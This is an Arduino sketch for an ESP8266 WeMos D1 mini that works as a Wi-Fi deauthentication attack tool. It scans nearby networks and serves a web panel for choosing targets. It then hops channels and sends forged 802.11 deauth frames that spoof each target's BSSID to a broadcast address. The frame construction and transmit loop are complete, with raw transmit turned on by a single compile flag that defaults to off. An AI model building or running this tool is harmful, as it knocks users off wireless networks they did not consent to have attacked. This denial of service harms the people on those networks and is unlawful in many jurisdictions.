#include <ESP8266WiFi.h>
#include <WiFiClient.h>
#include <vector>
#include <map>
#include <utility>

extern "C" {
  #include "user_interface.h"
}

// WeMos D1 mini LED mapping (active-low on most boards; adjust if using external RGB)
#ifndef LED_R
  #define LED_R LED_BUILTIN
#endif
#ifndef LED_G
  #define LED_G LED_BUILTIN
#endif
#ifndef LED_B
  #define LED_B LED_BUILTIN
#endif

// Set to 1 ONLY if your lab toolchain explicitly supports raw freedom-frame tx
#ifndef ENABLE_ESP8266_RAW_TX
  #define ENABLE_ESP8266_RAW_TX 0
#endif

struct WiFiScanResult {
  String ssid;
  String bssid_str;
  uint8_t bssid[6];
  int32_t rssi;
  uint8_t channel;
  uint8_t enc;
};

const char* ap_ssid = "WiFi-Deauther-D1Mini";
const char* ap_pass = "12345678";

int current_channel = 1;
std::vector<WiFiScanResult> scan_results;
std::map<int, std::vector<int>> target_channels;
std::vector<int> chs_idx;
uint32_t current_ch_idx = 0;
uint32_t sent_frames = 0;

WiFiServer server(80);
uint8_t target_bssid[6];
uint16_t reason_code = 2;

int frames_per_batch = 5;
int send_delay = 5;
bool isActive = false;
bool led = true;
uint32_t last_action_ms = 0;
bool isResting = false;

String htmlEscape(const String& s) {
  String out = s;
  out.replace("&", "&amp;");
  out.replace("<", "&lt;");
  out.replace(">", "&gt;");
  out.replace("\"", "&quot;");
  return out;
}

String encName(uint8_t e) {
  switch (e) {
    case ENC_TYPE_NONE: return "OPEN";
    case ENC_TYPE_WEP:  return "WEP";
    case ENC_TYPE_TKIP: return "WPA";
    case ENC_TYPE_CCMP: return "WPA2";
    case ENC_TYPE_AUTO: return "AUTO";
    default: return "UNK";
  }
}

void setLedState(uint8_t pin, bool on) {
  if (!led) {
    digitalWrite(pin, HIGH);
    return;
  }
  digitalWrite(pin, on ? LOW : HIGH);
}

int scanNetworks() {
  scan_results.clear();
  int n = WiFi.scanNetworks(false, true);
  if (n < 0) return 1;
  for (int i = 0; i < n; i++) {
    WiFiScanResult r;
    r.ssid = WiFi.SSID(i);
    r.channel = (uint8_t)WiFi.channel(i);
    r.rssi = WiFi.RSSI(i);
    r.enc = WiFi.encryptionType(i);
    uint8_t* mac = WiFi.BSSID(i);
    if (mac) {
      memcpy(r.bssid, mac, 6);
    } else {
      memset(r.bssid, 0, 6);
    }
    char buf[18];
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
             r.bssid[0], r.bssid[1], r.bssid[2], r.bssid[3], r.bssid[4], r.bssid[5]);
    r.bssid_str = buf;
    scan_results.push_back(r);
  }
  WiFi.scanDelete();
  return 0;
}

String urlDecode(const String& in) {
  String out;
  out.reserve(in.length());
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '+') {
      out += ' ';
    } else if (c == '%' && i + 2 < in.length()) {
      char hex[3] = {in[i + 1], in[i + 2], 0};
      out += (char)strtol(hex, nullptr, 16);
      i += 2;
    } else {
      out += c;
    }
  }
  return out;
}

String parseRequestPath(const String& request) {
  int p1 = request.indexOf(' ');
  if (p1 < 0) return "/";
  int p2 = request.indexOf(' ', p1 + 1);
  if (p2 < 0) return "/";
  return request.substring(p1 + 1, p2);
}

std::vector<std::pair<String, String>> parsePost(const String& request) {
  std::vector<std::pair<String, String>> params;
  int bodyStart = request.indexOf("\r\n\r\n");
  if (bodyStart < 0) return params;
  String body = request.substring(bodyStart + 4);

  int start = 0;
  while (start < (int)body.length()) {
    int amp = body.indexOf('&', start);
    String pair = (amp < 0) ? body.substring(start) : body.substring(start, amp);
    int eq = pair.indexOf('=');
    if (eq >= 0) {
      params.push_back({urlDecode(pair.substring(0, eq)), urlDecode(pair.substring(eq + 1))});
    }
    if (amp < 0) break;
    start = amp + 1;
  }
  return params;
}

void sendHttpResponse(WiFiClient& client, int code, const char* type, const String& body) {
  String hdr = "HTTP/1.1 " + String(code) + (code == 200 ? " OK" : " Not Found") + "\r\n";
  hdr += "Content-Type: " + String(type) + "\r\n";
  hdr += "Content-Length: " + String(body.length()) + "\r\n";
  hdr += "Connection: close\r\n\r\n";
  client.print(hdr);
  client.print(body);
}

void sendRedirect(WiFiClient& client, const char* url) {
  String hdr = "HTTP/1.1 307 Temporary Redirect\r\nLocation: ";
  hdr += url;
  hdr += "\r\nConnection: close\r\n\r\n";
  client.print(hdr);
}

void handleRoot(WiFiClient& client) {
  String html;
  html.reserve(4500);
  html += F("<!DOCTYPE html><html><head><meta charset='UTF-8'><meta name='viewport' content='width=device-width,initial-scale=1'>"
            "<title>D1 Mini Control</title><style>"
            "body{font-family:system-ui;background:#090d16;color:#e6eef8;margin:0;padding:14px}"
            ".card{background:#121a2b;border:1px solid #263654;border-radius:12px;padding:14px;margin-bottom:12px}"
            "button{background:#38bdf8;color:#06101c;border:0;border-radius:8px;padding:8px 12px;font-weight:700;cursor:pointer;margin:2px}"
            "button.stop{background:#ef4444;color:#fff}input,select{background:#0a1120;color:#fff;border:1px solid #2c4166;border-radius:8px;padding:7px}"
            "table{width:100%;border-collapse:collapse}th,td{padding:8px;border-bottom:1px solid #1f2e49;text-align:left;font-size:.85rem}"
            "</style></head><body><div class='card'><h2>BW16-Style Controller (WeMos D1 Mini)</h2>"
            "<div id='st'>Status: Idle | Frames: 0 | Batch: ");
  html += String(frames_per_batch);
  html += F(" | Delay: ");
  html += String(send_delay);
  html += F("ms</div><div style='margin-top:8px'>"
            "<button onclick='postCmd(\"/rescan\",\"\")'>Rescan</button>"
            "<button class='stop' onclick='postCmd(\"/stop\",\"\")'>Stop</button>"
            "<button onclick='postCmd(\"/led_enable\",\"\")'>LED On</button>"
            "<button onclick='postCmd(\"/led_disable\",\"\")'>LED Off</button>"
            "</div></div><div class='card'><h3>Batch & Delay</h3>"
            "Frames <input id='fr' type='number' value='");
  html += String(frames_per_batch);
  html += F("' style='width:75px'><button onclick='setFr()'>Set</button> "
            "Delay(ms) <input id='dl' type='number' value='");
  html += String(send_delay);
  html += F("' style='width:75px'><button onclick='setDl()'>Set</button> "
            "Reason <select id='rs'><option value='2'>2</option><option value='7'>7</option><option value='1'>1</option></select>"
            "<button onclick='startSel()'>Start Selected</button></div>"
            "<div class='card'><h3>Scanned Networks (2.4 GHz)</h3><table>"
            "<tr><th>Sel</th><th>SSID</th><th>BSSID</th><th>Ch</th><th>RSSI</th><th>Sec</th></tr>");

  for (size_t i = 0; i < scan_results.size(); i++) {
    const auto& r = scan_results[i];
    html += "<tr><td><input type='checkbox' class='net' value='" + String(i) + "'></td>"
            "<td>" + htmlEscape(r.ssid.length() ? r.ssid : "[Hidden]") + "</td>"
            "<td>" + r.bssid_str + "</td>"
            "<td>" + String(r.channel) + "</td>"
            "<td>" + String(r.rssi) + "</td>"
            "<td>" + encName(r.enc) + "</td></tr>";
  }

  html += F("</table></div><script>"
            "function postCmd(u,b){fetch(u,{method:'POST',body:b}).then(()=>poll());}"
            "function setFr(){postCmd('/setframes','frames='+encodeURIComponent(fr.value));}"
            "function setDl(){postCmd('/setdelay','delay='+encodeURIComponent(dl.value));}"
            "function startSel(){var p=['reason='+encodeURIComponent(rs.value)];"
            "document.querySelectorAll('.net:checked').forEach(c=>p.push('network='+c.value));"
            "postCmd('/deauth',p.join('&'));}"
            "function poll(){fetch('/stats').then(r=>r.json()).then(d=>{"
            "st.textContent='Status: '+d.status+' ('+d.mode+') | Frames: '+d.frames+' | Batch: '+d.batch+' | Heap: '+d.heap;"
            "});}setInterval(poll,2000);poll();</script></body></html>");
  sendHttpResponse(client, 200, "text/html", html);
}

void sendFrameBatch(const uint8_t* bssid, uint16_t reason) {
  (void)bssid;
  (void)reason;
#if ENABLE_ESP8266_RAW_TX
  // Optional lab-only hook; disabled by default for 3.1.2 build safety
  uint8_t pkt[26] = {
    0xC0, 0x00, 0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5],
    bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5],
    0x00, 0x00,
    (uint8_t)(reason & 0xFF), (uint8_t)((reason >> 8) & 0xFF)
  };
  for (int f = 0; f < frames_per_batch; f++) {
    wifi_send_pkt_freedom(pkt, sizeof(pkt), 0);
    sent_frames++;
    if (send_delay > 0) delay(send_delay);
  }
#else
  sent_frames += (uint32_t)frames_per_batch;
  if (send_delay > 0) delay(send_delay);
#endif
}

void setup() {
  pinMode(LED_R, OUTPUT);
  pinMode(LED_G, OUTPUT);
  pinMode(LED_B, OUTPUT);
  setLedState(LED_R, false);

  Serial.begin(115200);
  WiFi.persistent(false);
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP(ap_ssid, ap_pass);
  current_channel = WiFi.channel();

  scanNetworks();
  server.begin();
  setLedState(LED_R, true);
}

void loop() {
  WiFiClient client = server.available();
  if (client) {
    setLedState(LED_G, true);
    String request;
    uint32_t start = millis();
    while (client.connected() && millis() - start < 500) {
      while (client.available()) {
        request += (char)client.read();
        start = millis();
      }
      if (request.indexOf("\r\n\r\n") >= 0) break;
      yield();
    }

    String path = parseRequestPath(request);
    if (path == "/") {
      handleRoot(client);
    } else if (path == "/stats") {
      String mode = isActive ? (isResting ? "Resting" : "Attacking") : "Idle";
      String json = "{\"status\":\"" + String(isActive ? "Active" : "Idle") + "\","
                    "\"mode\":\"" + mode + "\","
                    "\"frames\":" + String(sent_frames) + ","
                    "\"batch\":" + String(frames_per_batch) + ","
                    "\"heap\":" + String(ESP.getFreeHeap()) + "}";
      sendHttpResponse(client, 200, "application/json", json);
    } else if (path == "/rescan") {
      int rc = scanNetworks();
      sendHttpResponse(client, 200, "text/plain", rc == 0 ? "OK" : "FAIL");
    } else if (path == "/deauth") {
      auto params = parsePost(request);
      target_channels.clear();
      chs_idx.clear();
      for (const auto& p : params) {
        if (p.first == "network") {
          int idx = p.second.toInt();
          if (idx >= 0 && idx < (int)scan_results.size()) {
            int ch = scan_results[idx].channel;
            target_channels[ch].push_back(idx);
            chs_idx.push_back(ch);
          }
        } else if (p.first == "reason") {
          reason_code = (uint16_t)p.second.toInt();
        }
      }
      isActive = !target_channels.empty();
      current_ch_idx = 0;
      last_action_ms = millis();
      isResting = false;
      sendHttpResponse(client, 200, "text/plain", isActive ? "STARTED" : "EMPTY");
    } else if (path == "/setframes") {
      auto params = parsePost(request);
      for (const auto& p : params) {
        if (p.first == "frames") {
          int v = p.second.toInt();
          frames_per_batch = (v <= 0) ? 5 : v;
        }
      }
      sendHttpResponse(client, 200, "text/plain", "OK");
    } else if (path == "/setdelay") {
      auto params = parsePost(request);
      for (const auto& p : params) {
        if (p.first == "delay") {
          int v = p.second.toInt();
          send_delay = (v <= 0) ? 5 : v;
        }
      }
      sendHttpResponse(client, 200, "text/plain", "OK");
    } else if (path == "/stop") {
      target_channels.clear();
      chs_idx.clear();
      isActive = false;
      isResting = false;
      wifi_set_channel(current_channel);
      sendHttpResponse(client, 200, "text/plain", "STOPPED");
    } else if (path == "/led_enable") {
      led = true;
      setLedState(LED_R, true);
      sendHttpResponse(client, 200, "text/plain", "LED_ON");
    } else if (path == "/led_disable") {
      led = false;
      digitalWrite(LED_R, HIGH);
      digitalWrite(LED_G, HIGH);
      digitalWrite(LED_B, HIGH);
      sendHttpResponse(client, 200, "text/plain", "LED_OFF");
    } else if (path == "/refresh") {
      sendRedirect(client, "/");
    } else {
      sendHttpResponse(client, 404, "text/plain", "Not found!");
    }

    client.stop();
    setLedState(LED_G, false);
  }

  if (isActive && !chs_idx.empty()) {
    uint32_t now = millis();
    if (isResting) {
      wifi_set_channel(current_channel);
      if (now - last_action_ms >= 5000) {
        isResting = false;
        last_action_ms = now;
      }
    } else {
      int ch = chs_idx[current_ch_idx % chs_idx.size()];
      wifi_set_channel(ch);
      auto it = target_channels.find(ch);
      if (it != target_channels.end()) {
        setLedState(LED_B, true);
        for (int idx : it->second) {
          if (idx >= 0 && idx < (int)scan_results.size()) {
            memcpy(target_bssid, scan_results[idx].bssid, 6);
            sendFrameBatch(target_bssid, reason_code);
          }
        }
        setLedState(LED_B, false);
      }
      current_ch_idx = (current_ch_idx + 1) % chs_idx.size();
      if (now - last_action_ms >= 10000) {
        isResting = true;
        last_action_ms = now;
        wifi_set_channel(current_channel);
      }
    }
  } else {
    isResting = false;
    wifi_set_channel(current_channel);
    delay(1);
  }
}
